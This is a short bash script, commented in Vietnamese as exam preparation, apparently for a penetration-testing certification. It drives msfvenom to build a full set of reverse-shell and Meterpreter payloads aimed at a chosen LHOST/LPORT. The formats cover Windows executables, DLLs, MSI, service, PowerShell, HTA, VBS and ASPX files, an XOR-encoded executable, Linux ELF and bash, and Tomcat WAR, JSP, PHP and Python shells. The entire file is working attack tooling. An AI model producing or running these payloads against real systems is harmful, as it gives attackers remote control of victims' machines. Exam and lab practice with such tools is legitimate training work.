#!/bin/bash
# Sinh nhanh bộ payload msfvenom cho bài thi.
# Usage: ./gen_payloads.sh <LHOST> <LPORT> [OUTDIR]
set -e
LHOST=${1:?Usage: $0 <LHOST> <LPORT> [OUTDIR]}
LPORT=${2:?Usage: $0 <LHOST> <LPORT> [OUTDIR]}
OUT=${3:-/home/kali/OnThi_2026/payloads}
mkdir -p "$OUT"

echo "[*] LHOST=$LHOST LPORT=$LPORT OUT=$OUT"

# Windows shell (stageless)
msfvenom -p windows/x64/shell_reverse_tcp LHOST=$LHOST LPORT=$LPORT -f exe -o "$OUT/win_shell.exe"
msfvenom -p windows/x64/shell_reverse_tcp LHOST=$LHOST LPORT=$LPORT -f dll -o "$OUT/win_shell.dll"
msfvenom -p windows/x64/shell_reverse_tcp LHOST=$LHOST LPORT=$LPORT -f msi -o "$OUT/win_shell.msi"
msfvenom -p windows/x64/shell_reverse_tcp LHOST=$LHOST LPORT=$LPORT -f exe-service -o "$OUT/win_shell_service.exe"
msfvenom -p windows/x64/shell_reverse_tcp LHOST=$LHOST LPORT=$LPORT -f ps1 -o "$OUT/win_shell.ps1"
msfvenom -p windows/x64/shell_reverse_tcp LHOST=$LHOST LPORT=$LPORT -f hta-psh -o "$OUT/win_shell.hta"
msfvenom -p windows/x64/shell_reverse_tcp LHOST=$LHOST LPORT=$LPORT -f vbs -o "$OUT/win_shell.vbs"
msfvenom -p windows/x64/shell_reverse_tcp LHOST=$LHOST LPORT=$LPORT -f aspx -o "$OUT/win_shell.aspx"
msfvenom -p windows/x64/shell_reverse_tcp LHOST=$LHOST LPORT=$LPORT -e x64/xor_dynamic -i 3 -f exe -o "$OUT/win_shell_encoded.exe"

# Windows meterpreter
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=$LHOST LPORT=$LPORT -f exe -o "$OUT/win_meterpreter.exe"
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=$LHOST LPORT=$LPORT -f dll -o "$OUT/win_meterpreter.dll"
msfvenom -p windows/x64/meterpreter/reverse_https LHOST=$LHOST LPORT=$LPORT -f exe -o "$OUT/win_meterpreter_https.exe"
msfvenom -p windows/x64/meterpreter_reverse_tcp LHOST=$LHOST LPORT=$LPORT -f exe -o "$OUT/win_meterpreter_stageless.exe"

# Linux
msfvenom -p linux/x64/shell_reverse_tcp LHOST=$LHOST LPORT=$LPORT -f elf -o "$OUT/linux_shell.elf"
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=$LHOST LPORT=$LPORT -f elf -o "$OUT/linux_meterpreter.elf"
msfvenom -p cmd/unix/reverse_bash LHOST=$LHOST LPORT=$LPORT -f raw -o "$OUT/linux_reverse_bash.sh"

# Web / Java / PHP / Python
msfvenom -p java/jsp_shell_reverse_tcp LHOST=$LHOST LPORT=$LPORT -f war -o "$OUT/tomcat_shell.war"
msfvenom -p java/jsp_shell_reverse_tcp LHOST=$LHOST LPORT=$LPORT -f raw -o "$OUT/jsp_shell.jsp"
msfvenom -p php/reverse_php LHOST=$LHOST LPORT=$LPORT -f raw -o "$OUT/php_reverse.php"
msfvenom -p python/meterpreter/reverse_tcp LHOST=$LHOST LPORT=$LPORT -f raw -o "$OUT/python_reverse.py"

chmod +x "$OUT/linux_shell.elf" "$OUT/linux_meterpreter.elf"
echo "[+] Done. Files:"
ls -lh "$OUT"
